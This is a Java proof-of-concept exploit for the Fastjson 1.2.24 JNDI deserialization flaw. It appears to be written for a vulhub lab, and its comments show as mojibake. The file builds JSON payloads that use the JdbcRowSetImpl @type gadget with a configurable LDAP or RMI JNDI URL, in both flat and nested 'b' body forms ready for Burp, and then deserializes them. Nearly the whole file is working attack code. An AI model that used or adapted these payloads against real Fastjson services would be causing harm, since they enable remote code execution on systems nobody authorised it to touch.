package com.nk7.v1224;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;

public class Fastjson1224JndiPoc {

    private static final String TYPE_JDBC_ROW_SET = "com.sun.rowset.JdbcRowSetImpl";

    private static final String DEFAULT_JNDI = "ldap://127.0.0.1:1389/TouchFile";
    public static final String DEFAULT_JNDI_RMI = "rmi://127.0.0.1:10000/TouchFile";
    public static final String DEFAULT_JNDI_LDAP = DEFAULT_JNDI;

    public static void main(String[] args) {
        String jndiUrl = args.length > 0 ? args[0] : DEFAULT_JNDI;
        deserialize(buildPayloadFlat(jndiUrl));
        deserialize(buildPayloadNestedB(jndiUrl));
    }

    /** 杩斿洖鍊煎彲浣?POST body锛孊urp 绮樿创锛涗笌甯﹀灞?{@code b} 鐨?{@link #buildPayloadNestedB} 浜岄€変竴銆?*/
    public static String buildPayloadFlat(String dataSourceName) {
        return "{"
                + "\"@type\":\"" + TYPE_JDBC_ROW_SET + "\","
                + "\"dataSourceName\":\"" + escapeJson(dataSourceName) + "\","
                + "\"autoCommit\":true"
                + "}";
    }

    /**
     * vulhub / Linux Burp锛歅OST 姝ｆ枃甯哥敤 {@code {"b":{...}}}锛涙湰鏂规硶杩斿洖鍊煎嵆璇?body锛堜笌 Repeater 绮樿创 JSON 绛変环锛屼粎绌烘牸鎹㈣鍙笉鍚岋級銆?
     */
    public static String buildPayloadNestedB(String dataSourceName) {
        String inner = buildPayloadFlat(dataSourceName);
        String body = inner.substring(1, inner.length() - 1);
        return "{\"b\":{" + body + "}}";
    }

    public static Object deserialize(String json) {
        ParserConfig parserConfig = new ParserConfig();
        return JSON.parseObject(json, Object.class, parserConfig, Feature.SupportNonPublicField);
    }

    private static String escapeJson(String s) {
        if (s == null) {
            return "";
        }
        return s.replace("\\", "\\\\").replace("\"", "\\\"");
    }
}

